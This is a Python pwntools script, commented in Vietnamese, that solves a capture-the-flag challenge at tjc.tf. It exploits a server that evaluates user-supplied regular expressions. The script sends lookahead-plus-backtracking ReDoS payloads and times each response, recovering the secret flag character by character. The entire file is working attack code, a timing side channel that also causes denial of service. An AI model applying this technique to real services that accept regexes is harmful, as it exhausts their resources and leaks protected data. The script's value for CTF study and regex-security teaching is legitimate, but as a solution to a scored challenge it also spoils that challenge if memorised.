from pwn import *
import time
import string
import re

def solve():
    # Khởi tạo kết nối tới server
    # Bật log_level = 'debug' nếu bạn muốn xem raw traffic
    context.log_level = 'info'
    r = remote('tjc.tf', 31005)

    # Đợi server load menu ban đầu
    r.recvuntil(b"regex> ")

    # Đo độ trễ mạng cơ bản (Baseline Latency) với một Regex sai lập tức
    r.sendline(b"^impossible_match_to_test_ping$")
    start_time = time.time()
    r.recvuntil(b"regex> ")
    baseline = time.time() - start_time
    
    # Ngưỡng timeout do server set là 0.20s. 
    # Ta cộng thêm baseline ping để lấy điểm chuẩn (Threshold).
    threshold = baseline + 0.15 
    log.info(f"Ping mạng cơ bản: {baseline:.3f}s | Ngưỡng Timeout ReDoS: {threshold:.3f}s")

    # Giả định format giải đấu
    known_flag = "tjctf{"
    
    # Ưu tiên các ký tự phổ biến trong CTF lên đầu để tiết kiệm queries
    alphabet = string.ascii_lowercase + string.digits + "_}" + string.ascii_uppercase + "!@#$%^&*()-"

    log.info("Bắt đầu brute-force time-based...")

    while True:
        found_char = False
        for char in alphabet:
            guess = known_flag + char
            
            # Escape các ký tự đặc biệt của regex có thể nằm trong flag (như _, }, $, *)
            escaped_guess = re.escape(guess)
            
            # ReDoS Payload: Lookahead + 35 lần .* + Chặn đuôi sai
            payload = f"^(?={escaped_guess})" + ".*" * 35 + "!$"
            
            r.sendline(payload.encode())
            
            # Bắt đầu đo thời gian phản hồi
            start = time.time()
            r.recvuntil(b"regex> ")
            elapsed = time.time() - start
            
            # In đè lên dòng hiện tại để terminal nhìn gọn hơn
            sys.stdout.write(f"\r[*] Đang thử: {guess} (Thời gian: {elapsed:.3f}s)")
            sys.stdout.flush()
            
            # Nếu thời gian phản hồi vượt ngưỡng, chứng tỏ ReDoS đã kích hoạt -> Guess đúng!
            if elapsed > threshold:
                known_flag = guess
                print(f"\n[+] Ký tự đúng! Cờ hiện tại: {known_flag}")
                found_char = True
                break
                
        if not found_char:
            log.error("\nKhông tìm thấy ký tự tiếp theo. Có thể bị nhiễu mạng hoặc hết format.")
            break
            
        if known_flag.endswith("}"):
            log.success(f"Hoàn thành! Flag: {known_flag}")
            break

    r.close()

if __name__ == "__main__":
    solve()